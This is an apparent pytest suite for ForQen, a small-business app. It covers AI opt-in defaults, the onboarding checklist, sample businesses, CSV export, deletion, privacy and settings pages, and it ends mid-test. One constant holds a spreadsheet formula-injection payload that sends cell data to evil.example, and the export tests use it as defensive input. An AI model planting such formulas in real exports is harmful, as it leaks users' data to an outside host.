"""Phase 4.4 in normal mode: first-run setup, the AI opt-in (and the guarantee that AI off means no provider call),
the Getting started checklist, sample businesses kept apart from real ones, export, complete deletion, leaving a
business, deleting an account, the Privacy page and Settings.

Everything runs against a temporary database with demo mode off, the way real users run ForQen.
"""

from __future__ import annotations

import csv
import io
import zipfile
from datetime import date

import pytest
import streamlit as st
from streamlit.testing.v1 import AppTest

from forqen.ai.providers import AIProvider, AIReply
from forqen.assistant.core.assistant import AI_OFF
from forqen.assistant.core.periods import PeriodName, financial_year, financial_year_start, resolve_period
from forqen.config import PROJECT_ROOT, AIProviderName
from forqen.data.repositories import BusinessExportReader
from forqen.data_control import (
    FORMULA_STARTS,
    NUMBER,
    account_blockers,
    delete_account,
    delete_business,
    export_business,
    leave_business,
    safe_cell,
)
from forqen.errors import PermissionDeniedError, ValidationError
from forqen.models.business import BusinessProfileInput, BusinessType
from forqen.models.identity import Role
from forqen.onboarding import show_checklist, steps
from forqen.samples import SAMPLES, create_sample
from tests.sidebar import switcher_names

APP = str(PROJECT_ROOT / "app.py")
PASSWORD = "harbour-lantern-42"
TOKEN = "fq_session_token"
BUSINESS = "fq_business_id"
HYPERLINK = '=HYPERLINK("http://evil.example/?x="&A1,"Click")'


@pytest.fixture(autouse=True)
def normal_mode(tmp_path, monkeypatch):
    monkeypatch.setenv("FORQEN_ENV_FILE", "")
    monkeypatch.setenv("FORQEN_ENV", "development")  # the demo businesses exist too, and must stay untouched
    monkeypatch.setenv("FORQEN_DEMO_MODE", "false")
    monkeypatch.setenv("FORQEN_AI_PROVIDER", "none")
    monkeypatch.delenv("GEMINI_API_KEY", raising=False)
    monkeypatch.setenv("FORQEN_DATABASE_PATH", str(tmp_path / "forqen.db"))
    st.cache_resource.clear()
    yield
    st.cache_resource.clear()


def services():
    from forqen.frontend.state import get_services

    return get_services()


class SpyProvider(AIProvider):
    """An AI provider that is ready to answer and records every request (it never leaves this computer)."""

    name = AIProviderName.GEMINI
    model = "spy-model"

    def __init__(self):
        self.requests = []

    def chat(self, messages, *, system="", tools=(), json_mode=False):
        self.requests.append(list(messages))
        return AIReply(text="A friendly general reply.")


def spy() -> SpyProvider:
    provider = SpyProvider()
    services().assistant.provider = provider
    services().documents._provider = provider
    return provider


def sign_up(email="ravi@example.com", name="Ravi Kumar", business="Ravi Traders", btype=BusinessType.RETAIL, *, setup=True):
    s = services()
    signed = s.accounts.sign_up(email, name, PASSWORD, business=BusinessProfileInput(business, "IN", "INR", btype))
    if setup:
        s.businesses.complete_setup(ctx_for(signed.token), BusinessProfileInput(business, "IN", "INR", btype),
                                    ai_enabled=False, fy_start_month=4)  # fmt: skip
    return signed


def ctx_for(token: str, business_id: str | None = None):
    s = services()
    principal = s.accounts.principal_for(token)
    real = [b.id for b, _ in s.access.accessible_businesses(principal) if not b.is_sample]
    return s.access.open_business(principal, business_id or real[0])


def invite(owner_token: str, role: Role, email: str, name: str):
    s = services()
    _, code = s.accounts.create_invite(ctx_for(owner_token), role)
    return s.accounts.sign_up(email, name, PASSWORD, invite_code=code)


def run(at: AppTest | None = None, token: str | None = None, business: str | None = None) -> AppTest:
    at = at or AppTest.from_file(APP, default_timeout=60)
    if token:
        at.session_state[TOKEN] = token
    if business:
        at.session_state[BUSINESS] = business
    at.run()
    assert not at.exception, [e.value for e in at.exception]
    return at


def open_page(at: AppTest, url_path: str) -> AppTest:
    at._page_hash = next(h for h, info in at._registered_pages.items() if info.get("url_pathname") == url_path)
    return run(at)


def bubbles(at: AppTest) -> int:
    """How many questions the Assistant page shows (each is a bubble, then its answer card)."""
    return sum(getattr(h.proto, "body", "").count('class="fq-user-bubble"') for h in at.get("html"))


def text(at: AppTest) -> str:
    parts = [m.value for m in at.markdown] + [c.value for c in at.caption] + [e.value for e in at.error] + [i.value for i in at.info]
    parts += [str(getattr(h, "proto", "")) for h in at.get("html")]
    return "\n".join(parts)


def import_examples(ctx) -> None:
    """Import ForQen's own example files (transactions and sales) into a business, as an owner would."""
    from forqen.modules.finance import importer as fin
    from forqen.modules.sales import importer as sal

    s = services()
    table = fin.read_table(fin.template_csv().encode(), "forqen-example-transactions.csv")
    report = fin.validate_rows(fin.build_staging(table, fin.guess_mapping(table.columns)), fin.ParseOptions(today=s.finance.today()),
                               s.finance.existing_records(ctx))  # fmt: skip
    s.finance.import_transactions(ctx, fin.build_plan(report, {c.row for c in report.checks}, source_name="example.csv"))
    table = sal.read_table(sal.template_csv(sal.Shape.LINES).encode(), "forqen-example-sales-items.csv")
    report = sal.validate_sales_rows(sal.build_staging(table, sal.guess_mapping(table.columns, sal.Shape.LINES)),
                                     sal.SalesParseOptions(sal.Shape.LINES, today=s.sales.today()))  # fmt: skip
    s.sales.import_orders(ctx, sal.build_plan(report), source_name="example.csv", shape="lines", rows_in_file=3, confirmed_new=True)


def rows_mentioning(value: str) -> dict[str, int]:
    """Every row, in every table, with a column exactly equal to `value` (a business id)."""
    found = {}
    with services().db.transaction() as conn:
        tables = [r[0] for r in conn.execute("SELECT name FROM sqlite_master WHERE type = 'table' AND name NOT LIKE 'sqlite_%'")]
        for table in tables:
            columns = [c[1] for c in conn.execute(f"PRAGMA table_info({table})")]
            where = " OR ".join(f'"{c}" = ?' for c in columns)
            n = conn.execute(f"SELECT COUNT(*) FROM {table} WHERE {where}", [value] * len(columns)).fetchone()[0]  # noqa: S608
            if n:
                found[table] = n
    return found


def snapshot(business_id: str) -> dict[str, list]:
    """Every row of every table that belongs to a business, for an untouched-check."""
    out = {}
    with services().db.transaction() as conn:
        tables = [r[0] for r in conn.execute("SELECT name FROM sqlite_master WHERE type = 'table' AND name NOT LIKE 'sqlite_%'")]
        for table in tables:
            columns = [c[1] for c in conn.execute(f"PRAGMA table_info({table})")]
            key = "business_id" if "business_id" in columns else ("id" if table == "businesses" else None)
            if key:
                out[table] = [tuple(r) for r in conn.execute(f"SELECT * FROM {table} WHERE {key} = ? ORDER BY rowid", (business_id,))]  # noqa: S608
    return out


# ---------------------------------------------------------------------------------------------------- Part A: first run


def test_a_new_business_starts_with_setup_and_ai_off():
    signed = sign_up(setup=False)
    business = ctx_for(signed.token).business
    assert (business.setup_done, business.ai_enabled, business.share_names, business.fy_start_month) == (False, False, False, 4)

    at = run(token=signed.token)
    page = text(at)
    assert "Set up your business" in page and "Use AI to write explanations?" in page
    assert "Task and reminder text is never sent" in page and "Without AI" in page
    assert "fq_pages" not in at.session_state  # only the setup step exists until it is done
    assert [t.value for t in at.toggle if t.label == "Use AI to write explanations"] == [False]  # off by default

    next(s for s in at.selectbox if s.label == "Business type").set_value(BusinessType.FOOD_AND_HOSPITALITY)
    next(t for t in at.text_input if t.label == "City (optional)").input("Mysuru")
    next(s for s in at.selectbox if s.label == "Financial year starts in").set_value(1)
    next(b for b in at.button if b.label == "Save and start").click()
    at = run(at)

    business = ctx_for(signed.token).business
    assert business.setup_done and not business.ai_enabled and business.fy_start_month == 1
    assert (business.business_type, business.city) == (BusinessType.FOOD_AND_HOSPITALITY, "Mysuru")
    assert "Getting started" in text(at)  # Home, with the checklist
    entries = [e for e in ctx_for(signed.token).audit_log().recent(20) if e.action == "business.setup"]
    assert entries and "AI explanations off" in entries[0].details  # the choice is in the activity log


def test_only_an_owner_completes_setup_or_changes_the_ai_choice():
    owner = sign_up()
    viewer = invite(owner.token, Role.VIEWER, "vik@example.com", "Vik")
    admin = invite(owner.token, Role.ADMIN, "asha@example.com", "Asha")
    for member in (viewer, admin):
        ctx = ctx_for(member.token)
        with pytest.raises(PermissionDeniedError):
            services().businesses.set_choices(ctx, ai_enabled=True, share_names=True, fy_start_month=4)
        with pytest.raises(PermissionDeniedError):
            services().businesses.complete_setup(ctx, BusinessProfileInput("X", "IN", "INR", BusinessType.OTHER), ai_enabled=True,
                                                 fy_start_month=4)  # fmt: skip
    with pytest.raises(ValidationError):
        services().businesses.set_choices(ctx_for(owner.token), ai_enabled=False, share_names=False, fy_start_month=13)


def test_changing_the_choices_is_logged_in_plain_words():
    owner = sign_up()
    services().businesses.set_choices(ctx_for(owner.token), ai_enabled=True, share_names=False, fy_start_month=4)
    services().businesses.set_choices(ctx_for(owner.token), ai_enabled=False, share_names=True, fy_start_month=1)
    details = [e.details for e in ctx_for(owner.token).audit_log().recent(10) if e.action == "business.choices_changed"]
    assert details == ["AI explanations off; customer, supplier and staff names shared with the AI; financial year starts in "
                       "January.", "AI explanations on."]  # fmt: skip


def test_seeded_demo_businesses_keep_ai_on_and_real_ones_start_off():
    s = services()
    with s.db.transaction() as conn:
        flags = dict(conn.execute("SELECT id, ai_enabled FROM businesses WHERE is_demo = 1").fetchall())
    assert flags and all(flags.values())
    assert not ctx_for(sign_up().token).business.ai_enabled


# ---------------------------------------------------------------------------------------------------- the AI-off guarantee


def test_ai_off_the_assistant_never_calls_the_provider():
    provider = spy()
    signed = sign_up()
    ctx = ctx_for(signed.token)
    import_examples(ctx)
    for question in ("Write a short welcome note for my customers", "What was my revenue in September 2026?",
                     "Explain my expenses", "hello"):  # fmt: skip
        answer = services().assistant.answer(ctx, question, share_names=True)
        assert answer.text  # an answer still comes: verified figures or a template
    assert provider.requests == []  # not a single request to the AI provider
    off = services().assistant.answer(ctx, "Write a short welcome note for my customers")
    assert AI_OFF in (off.error or "") + off.text and off.models_contacted == ()

    services().businesses.set_choices(ctx, ai_enabled=True, share_names=False, fy_start_month=4)
    services().assistant.answer(ctx_for(signed.token), "Write a short welcome note for my customers")
    assert len(provider.requests) >= 1  # the same question does reach the provider once the Owner switches AI on


def test_ai_off_document_ai_helpers_are_refused_before_any_call():
    provider = spy()
    ctx = ctx_for(sign_up().token)
    for helper in (lambda: services().documents.ai_extract(ctx, None), lambda: services().documents.ai_categorise(ctx, None, [])):
        with pytest.raises(ValidationError, match="AI is switched off"):
            helper()  # refused before the document is even looked at
    assert provider.requests == []


def test_ai_off_the_finance_documents_page_offers_no_ai_help():
    spy()
    signed = sign_up()
    at = open_page(run(token=signed.token), "finance-import")
    assert not any("AI" in b.label and "interpret" in b.label.lower() for b in at.button)


# ---------------------------------------------------------------------------------------------------- the checklist


def test_the_checklist_ticks_itself_from_real_records_only():
    from forqen.modules.admin.models import StaffDraft

    owner = sign_up()
    ctx = ctx_for(owner.token)
    assert [s.done for s in steps(services(), ctx)] == [False] * 5 and show_checklist(services(), ctx)
    assert [s.page for s in steps(services(), ctx)] == ["add-data", "add-data-sales", "stock-purchases", "team",
                                                        "settings-members"]  # fmt: skip  (Phase 8.1 addresses)

    import_examples(ctx)
    done = {s.key: s.done for s in steps(services(), ctx)}
    assert done == {"money": True, "sales": True, "stock": False, "admin": False, "team": False}
    services().admin.add_staff(ctx, StaffDraft("Mahesh Gowda", "Cook"))
    services().accounts.create_invite(ctx, Role.VIEWER)
    done = {s.key: s.done for s in steps(services(), ctx)}
    assert done == {"money": True, "sales": True, "stock": False, "admin": True, "team": True}


def test_the_checklist_order_follows_the_business_type_and_hides_nothing():
    ctx = ctx_for(sign_up(btype=BusinessType.FOOD_AND_HOSPITALITY).token)
    assert [s.key for s in steps(services(), ctx)] == ["money", "stock", "admin", "sales", "team"]


def test_the_checklist_shows_for_the_owner_only_and_can_be_dismissed():
    owner = sign_up()
    viewer = invite(owner.token, Role.VIEWER, "vik@example.com", "Vik")
    assert not show_checklist(services(), ctx_for(viewer.token))
    assert "Getting started" in text(run(token=owner.token))
    at = run(token=owner.token)
    next(b for b in at.button if b.label == "Dismiss").click()
    at = run(at)
    assert "Getting started" not in text(at) and not show_checklist(services(), ctx_for(owner.token))


def test_example_files_are_marked_and_import_into_a_real_business():
    from forqen.modules.finance.importer import template_csv as finance_example
    from forqen.modules.inventory.importer import ImportKind
    from forqen.modules.inventory.importer import template_csv as inventory_example
    from forqen.modules.sales.importer import Shape
    from forqen.modules.sales.importer import template_csv as sales_example

    files = [finance_example(), sales_example(Shape.LINES), sales_example(Shape.TOTALS)] + [inventory_example(k) for k in ImportKind]
    for content in files:
        header, *rows = list(csv.reader(io.StringIO(content)))
        assert len(header) >= 4 and 2 <= len(rows) <= 3
        assert all(any("EXAMPLE" in cell.upper() for cell in row) for row in rows), content  # every row says it is an example
    ctx = ctx_for(sign_up().token)
    import_examples(ctx)
    assert services().finance.data_state(ctx).real_transactions == 3 and services().sales.data_state(ctx).real_orders == 2


# ---------------------------------------------------------------------------------------------------- Part B: sample businesses


def test_demo_data_never_goes_into_a_real_business_in_normal_mode():
    from forqen.demo.loader import load_demo

    ctx = ctx_for(sign_up().token)
    with pytest.raises(ValidationError, match="only be added to a sample business"):
        load_demo(services(), ctx)
    assert services().finance.data_state(ctx).is_empty and services().sales.data_state(ctx).is_empty


def test_explore_a_sample_business_creates_a_separate_marked_business():
    owner = sign_up()
    real = ctx_for(owner.token)
    before = snapshot(real.business.id)
    sample_id = create_sample(services(), real.principal, "traders")
    sample = ctx_for(owner.token, sample_id)
    assert sample.business.is_sample and sample.business.name == SAMPLES["traders"][0] and sample.role is Role.OWNER
    assert not sample.business.is_demo and not sample.business.ai_enabled
    assert not services().finance.data_state(sample).is_empty and not services().sales.data_state(sample).is_empty
    assert create_sample(services(), real.principal, "traders") == sample_id  # one per kind, not a new one each click
    assert snapshot(real.business.id) == before  # the real business got nothing
    assert not show_checklist(services(), sample)

    at = run(token=owner.token, business=sample_id)
    for url_path in ("", "finance", "sales", "settings"):
        page = text(open_page(at, url_path))
        assert "SAMPLE BUSINESS" in page and "synthetic" in page, url_path  # marked on every page
    assert SAMPLES["traders"][0] in switcher_names(at)  # and in the switcher


def test_the_real_business_offers_a_sample_not_demo_data():
    at = open_page(run(token=sign_up().token), "finance")
    labels = [b.label for b in at.button]
    assert any(b.startswith("Explore a sample business") for b in labels) and not any("demo data" in b.lower() for b in labels)


def test_clicking_explore_opens_the_new_sample_business():
    signed = sign_up()
    at = open_page(run(token=signed.token), "sales")
    next(b for b in at.button if b.label.startswith("Explore a sample business")).click()
    at = run(at)
    at = run(at)  # the rerun the button asks for
    sample = next(b for b, _ in services().access.accessible_businesses(ctx_for(signed.token).principal) if b.is_sample)
    assert at.session_state[BUSINESS] == sample.id and "SAMPLE BUSINESS" in text(at)


def test_joining_with_an_invite_selects_the_new_business():
    owner = sign_up()
    _, code = services().accounts.create_invite(ctx_for(owner.token), Role.VIEWER)
    other = sign_up("priya@example.com", "Priya", "Priya Textiles")
    at = open_page(run(token=other.token), "settings")  # Settings → Account → Join another business
    next(t for t in at.text_input if t.label == "Invite code").input(code)
    next(b for b in at.button if b.label == "Join").click()
    at = run(at)
    at = run(at)
    assert at.session_state[BUSINESS] == ctx_for(owner.token).business.id


def test_the_sample_offer_stays_after_real_records_are_imported():
    """The sample is a separate business, so the offer does not depend on what the real business already holds."""
    signed = sign_up()
    import_examples(ctx_for(signed.token))  # finance and sales now hold real records; inventory is still empty
    at = open_page(run(token=signed.token), "inventory")
    assert any(b.label.startswith("Explore a sample business") for b in at.button)


def test_a_sample_business_offers_no_remove_demo_data_anywhere():
    """Deleting the sample is the way to empty it: no page offers to remove its records, and pages that would ask to
    remove demo data first say what to do instead."""
    owner = sign_up()
    sample_id = create_sample(services(), ctx_for(owner.token).principal, "traders")
    at = run(token=owner.token, business=sample_id)
    pages = {info.get("url_pathname"): h for h, info in at._registered_pages.items()}
    shown = []
    for url_path, page_hash in pages.items():
        at._page_hash = page_hash
        at.run()
        assert not at.exception, url_path
        labels = [str(getattr(n, "proto", "")) for n in _walk(at._tree)]
        assert not any("Remove demo data" in label or "Yes, remove demo data" in label for label in labels), url_path
        shown.append(" ".join(labels))
    page_text = "\n".join(shown)
    assert "its synthetic records stay until you delete the whole sample" in page_text
    assert "switch to your own business in the sidebar" in page_text  # on the import and entry pages


def _walk(node):
    yield node
    for child in (getattr(node, "children", None) or {}).values():
        yield from _walk(child)


def test_a_sample_business_is_deleted_in_one_step_and_the_real_business_is_untouched():
    owner = sign_up()
    real = ctx_for(owner.token)
    import_examples(real)
    before = snapshot(real.business.id)
    sample_id = create_sample(services(), real.principal, "restaurant")
    sample = ctx_for(owner.token, sample_id)

    at = open_page(run(token=owner.token, business=sample_id), "settings-data")
    next(b for b in at.button if b.label == "Yes, delete the sample business").click()
    run(at)
    assert rows_mentioning(sample_id) == {}
    assert snapshot(real.business.id) == before
    assert [b.id for b, _ in services().access.accessible_businesses(sample.principal)] == [real.business.id]


# ---------------------------------------------------------------------------------------------------- Part C: export


@pytest.mark.parametrize("value", ["=SUM(A1)", "+1", "-1+1", "-cmd", "@cmd", "\tx", "\rx", HYPERLINK])
def test_formula_like_cells_are_neutralised(value):
    assert safe_cell(value) == "'" + value and not safe_cell(value).startswith(FORMULA_STARTS)


def test_plain_cells_are_left_alone():
    assert [safe_cell(v) for v in ("Ravi", "12.50", "", None, 3)] == ["Ravi", "12.50", "", "", "3"]


def test_negative_numbers_are_exported_as_plain_numbers():
    from decimal import Decimal

    from forqen.data_control import _csv

    assert [safe_cell(v) for v in (Decimal("-12.50"), -3, -2.5, "-12.50", "-2")] == ["-12.50", "-3", "-2.5", "-12.50", "-2"]
    header, row = list(csv.reader(io.StringIO(_csv(["note", "amount_paise", "quantity"], [("-loss", -1250, "-2.5")]))))
    assert header == ["Note", "Amount (₹)", "Quantity"] and row == ["'-loss", "-12.50", "-2.5"]  # sums work; text stays text


def test_export_is_a_zip_of_readable_csv_files_with_formulas_neutralised():
    from forqen.modules.admin.models import StaffDraft

    owner = sign_up()
    ctx = ctx_for(owner.token)
    import_examples(ctx)
    services().admin.add_staff(ctx, StaffDraft(HYPERLINK, "Cook"))
    archive = zipfile.ZipFile(io.BytesIO(export_business(services(), ctx)))
    names = set(archive.namelist())
    assert {"README.txt", "business.csv", "members.csv", "finance_transactions.csv", "sales_orders.csv", "admin_staff.csv"} <= names

    def table(name):
        return list(csv.DictReader(io.StringIO(archive.read(name).decode("utf-8-sig"))))

    money = table("finance_transactions.csv")
    assert {r["Amount (₹)"] for r in money} == {"25000.00", "18000.00", "3240.50"}  # rupees with paise
    assert {r["Date"] for r in money} == {"2026-09-01", "2026-09-05", "2026-09-08"}  # ISO dates
    assert all("Business id" not in r for r in money)
    [staff] = table("admin_staff.csv")
    assert staff["Name"] == "'" + HYPERLINK  # read as text, never run
    for name in names - {"README.txt"}:
        for row in csv.reader(io.StringIO(archive.read(name).decode("utf-8-sig"))):
            assert not any(cell.startswith(FORMULA_STARTS) and not NUMBER.fullmatch(cell) for cell in row), (name, row)
    assert [r["Email"] for r in table("members.csv")] == ["ravi@example.com"]
    readme = archive.read("README.txt").decode()
    assert "finance_transactions.csv (3 rows)" in readme and "apostrophe" in readme and "-12.50" in readme and "backup" in readme.lower()
    assert any(e.action == "data.exported" for e in ctx.audit_log().recent(10))


def test_export_is_owner_only():
    owner = sign_up()
    for role, email in ((Role.ADMIN, "asha@example.com"), (Role.ACCOUNTANT, "ca@example.com"), (Role.VIEWER, "vik@example.com")):
        member = invite(owner.token, role, email, role.value)
        with pytest.raises(PermissionDeniedError):
            export_business(services(), ctx_for(member.token))


def test_export_only_contains_this_business():
    ravi = sign_up()
    import_examples(ctx_for(ravi.token))
    priya = ctx_for(sign_up("priya@example.com", "Priya", "Priya Textiles").token)
    archive = zipfile.ZipFile(io.BytesIO(export_business(services(), priya)))
    assert "Ravi" not in archive.read("members.csv").decode("utf-8-sig")
    assert len(archive.read("finance_transactions.csv").decode("utf-8-sig").strip().splitlines()) == 1  # the header only


# ---------------------------------------------------------------------------------------------------- Part C: deletion


def fill(ctx, owner_token):
    """Records in every module, an invite, a second member and an uploaded file."""
    from forqen.modules.admin.models import StaffDraft, TaskDraft
    from forqen.modules.inventory.importer import InventoryParseOptions, validate_purchase_rows

    s = services()
    import_examples(ctx)
    inventory = s.inventory
    rows = [{"row": 2, "reference": "PB-1", "date": "03/09/2026", "supplier": "Vidyut Cables", "product": "Copper wire",
             "quantity": "20", "unit_cost": "1540", "line_total": None, "unit": "roll"}]  # fmt: skip
    report = validate_purchase_rows(rows, InventoryParseOptions(today=inventory.today()), known_products=inventory.known_products(ctx))
    inventory.import_purchases(ctx, report, source_name="bills.csv", confirmed=True)
    staff = s.admin.add_staff(ctx, StaffDraft("Mahesh Gowda", "Cook"))
    s.admin.add_task(ctx, TaskDraft("Call the supplier", assignee_staff_id=staff))
    s.accounts.create_invite(ctx, Role.VIEWER)
    member = invite(owner_token, Role.ADMIN, f"asha-{ctx.business.id[-4:]}@example.com", "Asha")
    folder = s.settings.database_path.parent / "documents" / ctx.business.id
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "statement.pdf").write_bytes(b"%PDF-1.4 example")
    return member, folder


def test_deleting_a_business_removes_every_row_and_leaves_others_untouched():
    ravi = sign_up()
    ctx = ctx_for(ravi.token)
    member, folder = fill(ctx, ravi.token)
    priya = sign_up("priya@example.com", "Priya", "Priya Textiles")
    other = ctx_for(priya.token)
    fill(other, priya.token)
    keep = {bid: snapshot(bid) for bid in (other.business.id, "biz_demo_traders", "biz_demo_kitchen")}
    assert sum(BusinessExportReader(services().db, ctx.business.id).remaining_rows().values()) > 20

    with pytest.raises(ValidationError, match="exactly"):
        delete_business(services(), ctx, "ravi traders")  # the exact name is required
    with pytest.raises(PermissionDeniedError):
        delete_business(services(), ctx_for(member.token), ctx.business.name)  # an Admin is not an Owner
    delete_business(services(), ctx, ctx.business.name)

    assert rows_mentioning(ctx.business.id) == {}  # not one row, in any table, still points at it
    assert not folder.exists()
    assert {bid: snapshot(bid) for bid in keep} == keep  # the other real business and the demo businesses are untouched
    [event] = [e for e in services().accounts.events() if e.event == "business_deleted"]
    assert ctx.business.id in event.details and "Ravi Traders" not in event.details and "Mahesh" not in event.details
    assert services().accounts.principal_for(ravi.token) is not None  # the user keeps their account
    assert services().access.accessible_businesses(services().accounts.principal_for(member.token)) == []


def test_seeded_demo_businesses_cannot_be_deleted_from_the_app(demo_owner_ctx):
    with pytest.raises(ValidationError, match="demo business"):
        delete_business(services(), demo_owner_ctx, demo_owner_ctx.business.name)


@pytest.fixture
def demo_owner_ctx():
    """An Owner's context on a seeded demo business, in demo mode (where demo users exist)."""
    from forqen.app_factory import build_services
    from forqen.config import load_settings

    mp = pytest.MonkeyPatch()
    mp.setenv("FORQEN_DEMO_MODE", "true")
    try:
        demo = build_services(load_settings())
    finally:
        mp.undo()
    return demo.access.open_business(demo.auth.sign_in("usr_demo_asha"), "biz_demo_traders")


def test_the_delete_screen_asks_for_the_name_and_explains_backups():
    owner = sign_up()
    business_id = ctx_for(owner.token).business.id
    at = open_page(run(token=owner.token), "settings-data")
    page = text(at)
    assert "Deleting is permanent" in page and "backup" in page.lower() and "last 7 days and of each of the last 4 weeks" in page
    button = next(b for b in at.button if b.label == "Delete this business permanently")
    assert button.disabled
    next(t for t in at.text_input if t.label.startswith("Type the business name")).input("Ravi Traders")
    at = run(at)
    next(b for b in at.button if b.label == "Delete this business permanently").click()
    at = run(at)
    assert rows_mentioning(business_id) == {}
    assert [b for b, _ in services().access.accessible_businesses(services().accounts.principal_for(owner.token))] == []


# ---------------------------------------------------------------------------------------------------- leave and delete account


def test_any_member_but_the_last_owner_can_leave():
    owner = sign_up()
    admin = invite(owner.token, Role.ADMIN, "asha@example.com", "Asha")
    with pytest.raises(ValidationError, match="only Owner"):
        leave_business(services(), ctx_for(owner.token))
    business_id = ctx_for(owner.token).business.id
    leave_business(services(), ctx_for(admin.token))
    assert services().access.accessible_businesses(services().accounts.principal_for(admin.token)) == []
    assert any(e.event == "left_business" and business_id in e.details for e in services().accounts.events())
    assert any(e.action == "member.left" for e in ctx_for(owner.token).audit_log().recent(10))

    second = invite(owner.token, Role.ADMIN, "meera@example.com", "Meera")
    ctx = ctx_for(owner.token)
    services().accounts.change_role(ctx, second.principal.user.id, Role.OWNER)
    leave_business(services(), ctx_for(owner.token))  # no longer the last Owner
    assert services().access.accessible_businesses(services().accounts.principal_for(owner.token)) == []


def test_deleting_an_account_removes_the_user_their_sessions_and_memberships():
    owner = sign_up()
    member = invite(owner.token, Role.ACCOUNTANT, "ca@example.com", "CA Desai")
    principal = member.principal
    with pytest.raises(ValidationError, match="password"):
        delete_account(services(), principal, "wrong-password-1")
    delete_account(services(), principal, PASSWORD)
    assert services().accounts.principal_for(member.token) is None
    assert [u.display_name for u, _ in services().accounts.members(ctx_for(owner.token))] == ["Ravi Kumar"]
    assert rows_mentioning(principal.user.id).keys() <= {"security_events", "audit_log"}  # only the record that it happened
    assert [e.user_id for e in services().accounts.events() if e.event == "account_deleted"] == [None]  # no link kept to the person
    with pytest.raises(PermissionDeniedError):
        services().accounts.sign_in("ca@example.com", PASSWORD)


def test_the_last_owner_cannot_delete_their_account_until_the_business_is_handed_over_or_deleted():
    owner = sign_up()
    member = invite(owner.token, Role.ADMIN, "asha@example.com", "Asha")
    assert account_blockers(services(), owner.principal) == ["Ravi Traders"]
    with pytest.raises(ValidationError, match="only Owner of Ravi Traders"):
        delete_account(services(), owner.principal, PASSWORD)
    ctx = ctx_for(owner.token)
    services().accounts.change_role(ctx, member.principal.user.id, Role.OWNER)
    delete_account(services(), owner.principal, PASSWORD)
    assert services().accounts.principal_for(owner.token) is None
    assert ctx_for(member.token).business.name == "Ravi Traders"  # the business carries on with its new Owner


def test_a_sole_owner_deletes_the_business_before_the_account():
    owner = sign_up()  # alone in the business
    assert account_blockers(services(), owner.principal) == ["Ravi Traders"]
    ctx = ctx_for(owner.token)
    delete_business(services(), ctx, "Ravi Traders")
    delete_account(services(), owner.principal, PASSWORD)
    assert rows_mentioning(owner.principal.user.id).keys() <= {"security_events"}


def test_wrong_passwords_on_account_deletion_count_as_failed_sign_ins():
    member = invite(sign_up().token, Role.VIEWER, "vik@example.com", "Vik")
    for _ in range(2):
        with pytest.raises(ValidationError):
            delete_account(services(), member.principal, "not-the-password")
    assert sum(e.event == "login_failure" for e in services().accounts.events()) >= 2


# ---------------------------------------------------------------------------------------------------- Part D: privacy and settings


def test_the_privacy_page_matches_the_configuration():
    from forqen.frontend.pages.privacy import PrivacyFacts, privacy_facts, sections

    ctx = ctx_for(sign_up().token)
    facts = privacy_facts(services(), ctx)
    assert facts.provider == services().settings.ai.provider.label and facts.provider_configured == services().ai.available
    assert facts.ai_on is ctx.business.ai_enabled is False and facts.names_shared is False
    assert facts.database == str(services().settings.database_path)
    page = "\n".join(t + "\n" + body for t, body in sections(facts, "Ravi Traders"))
    assert "No AI service is set up" in page and "Gemini" not in page.split("What else")[0].split("AI: when")[0]
    assert "Task and reminder text is never sent" in page and "only read your records" in page
    assert "not accounting software" in page and "GST" in page and "last 7 days and of each of the last 4 weeks" in page

    assert AIProviderName.GEMINI.label == "Google Gemini"  # the name the page uses for the Gemini tier statement
    gemini_on = PrivacyFacts("Google Gemini", True, True, False, "db", "docs", True)
    from forqen.frontend.pages.privacy import google_section

    every = sections(gemini_on, "Ravi Traders")
    assert google_section() in every  # the Sign in with Google section, which names Google as the sign-in provider...
    text_on = "\n".join(b for section in every if section != google_section() for b in section[1:])  # ...and nothing else may
    assert "AI explanations are **on**" in text_on and "free tier" in text_on and "paid tier" in text_on
    from forqen.frontend.pages.privacy import provider_sentence

    sentence = provider_sentence(gemini_on)
    assert "third-party processor" in sentence and "people at Google may read it" in sentence and "paid tier" in sentence
    assert "ForQen will use the paid tier before it is used with real customers' data" in sentence
    assert sum(text_on.count(w) for w in ("Google", "Gemini")) == sum(sentence.count(w) for w in ("Google", "Gemini"))  # only there
    assert "Google Fonts" not in text_on and "contacts no other website" in text_on  # the font is bundled (Phase 4.5)
    gemini_off = PrivacyFacts("Google Gemini", True, False, True, "db", "docs", True)
    text_off = "\n".join(b for _, b in sections(gemini_off, "Ravi Traders"))
    assert "AI explanations are **off**" in text_off and "**are shared**" in text_off


def test_the_privacy_page_follows_the_business_choice_live():
    from forqen.frontend.pages.privacy import privacy_facts

    owner = sign_up()
    services().businesses.set_choices(ctx_for(owner.token), ai_enabled=True, share_names=True, fy_start_month=4)
    facts = privacy_facts(services(), ctx_for(owner.token))
    assert facts.ai_on and facts.names_shared
    page = text(open_page(run(token=owner.token), "privacy"))
    assert "What ForQen stores" in page and "not a legal agreement" in page


def test_streamlit_usage_statistics_are_off_as_the_privacy_page_says():
    from forqen.frontend.pages.privacy import _usage_stats_off

    assert _usage_stats_off()


def test_settings_shows_choices_to_owners_and_a_read_only_view_to_others():
    owner = sign_up()
    viewer = invite(owner.token, Role.VIEWER, "vik@example.com", "Vik")
    at = open_page(run(token=owner.token), "settings-ai")  # Settings → Assistant and AI (Phase 8.3): a switch saves at once
    toggles = {t.label: t.value for t in at.toggle}
    assert toggles["Use AI to write explanations"] is False and "Share customer, supplier and staff names with the AI" in toggles
    next(t for t in at.toggle if t.label == "Use AI to write explanations").set_value(True)
    run(at)
    assert ctx_for(owner.token).business.ai_enabled
    assert any(e.action == "business.choices_changed" for e in ctx_for(owner.token).audit_log().recent(10))

    at = open_page(run(token=viewer.token), "settings-ai")
    assert all(t.disabled for t in at.toggle if t.label == "Use AI to write explanations")
    assert "Only an Owner can change these." in text(at)
    page = text(open_page(at, "data"))
    assert "Only an Owner can export or delete" in page and "Prepare export" not in [b.label for b in at.button]
    assert "Leave this business" in page and "Delete my account" in page


def test_the_owner_sees_export_and_delete_on_your_data():
    at = open_page(run(token=sign_up().token), "data")
    labels = [b.label for b in at.button]
    assert "Prepare export" in labels and "Delete this business permanently" in labels
    assert "You are the only Owner, so you cannot leave" in text(at)


# ---------------------------------------------------------------------------------------------------- financial year start


def test_the_financial_year_start_follows_the_business():
    today = date(2026, 10, 17)
    assert financial_year_start(today) == date(2026, 4, 1)  # India's default
    with financial_year(1):
        assert financial_year_start(today) == date(2026, 1, 1)
        period = resolve_period(PeriodName.THIS_FINANCIAL_YEAR, today)
